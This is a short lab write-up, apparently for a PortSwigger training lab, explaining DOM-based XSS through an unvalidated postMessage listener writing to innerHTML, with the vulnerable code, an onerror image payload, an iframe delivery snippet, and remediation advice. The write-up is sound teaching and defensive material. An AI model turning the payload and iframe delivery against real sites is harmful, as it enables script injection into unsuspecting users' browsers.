Markdown

````
---
tags:
  - web-security
  - xss
  - dom-xss
  - postmessage
  - portswigger-lab
date: 2026-08-17
---

# DOM XSS via web message (`postMessage`)

## 📌 Summary
This lab demonstrates how an insecure event listener handling Web Messages (`window.addEventListener('message')`) can lead to **DOM-based Cross-Site Scripting (DOM XSS)** when incoming data is written directly to the DOM using dangerous sinks like `innerHTML`.

---

## 🔍 Vulnerability Details

* **Vulnerable Sink:** `innerHTML`
* **Source:** `window.addEventListener('message', ...)`
* **Issue:** The site listens for incoming cross-origin messages without validating the origin (`e.origin`) or sanitizing the payload (`e.data`).

### Vulnerable Code Snippet
```javascript
window.addEventListener('message', function(e) {
    document.getElementById('ads').innerHTML = e.data;
});
````

## 🚀 Exploitation

Since `innerHTML` executes HTML code, injecting an `<img>` tag with an invalid `src` attribute triggers the `onerror` event handler, allowing arbitrary JavaScript execution.

### Payload

HTML

```
<img src="x" onerror="print()">
```

## 💣 Exploit Server Delivery

To deliver the payload from an attacker-controlled site, an `<iframe>` is used to load the vulnerable page, followed by `postMessage()` once the frame loads.

HTML

```
<iframe src="[https://VULNERABLE-TARGET-SITE.web-security-academy.net/](https://VULNERABLE-TARGET-SITE.web-security-academy.net/)" onload="this.contentWindow.postMessage('<img src=x onerror=print()>', '*')"></iframe>
```

## 🛡️ Remediation & Prevention

1. **Verify the Origin:** Always check `e.origin` before processing the message to ensure it comes from a trusted domain.
    
    JavaScript
    
    ```
    window.addEventListener('message', function(e) {
        if (e.origin !== '[https://trusted-app.com](https://trusted-app.com)') return;
        // Process message safe
    });
    ```
    
2. **Avoid Dangerous Sinks:** Avoid using `innerHTML` for dynamic content. Use safer alternatives like `textContent` or `innerText`.
    
    JavaScript
    
    ```
    document.getElementById('ads').textContent = e.data;
    ```
    
3. **Sanitize Input:** If HTML rendering is strictly required, sanitize `e.data` using a robust library like **DOMPurify** before setting `innerHTML`.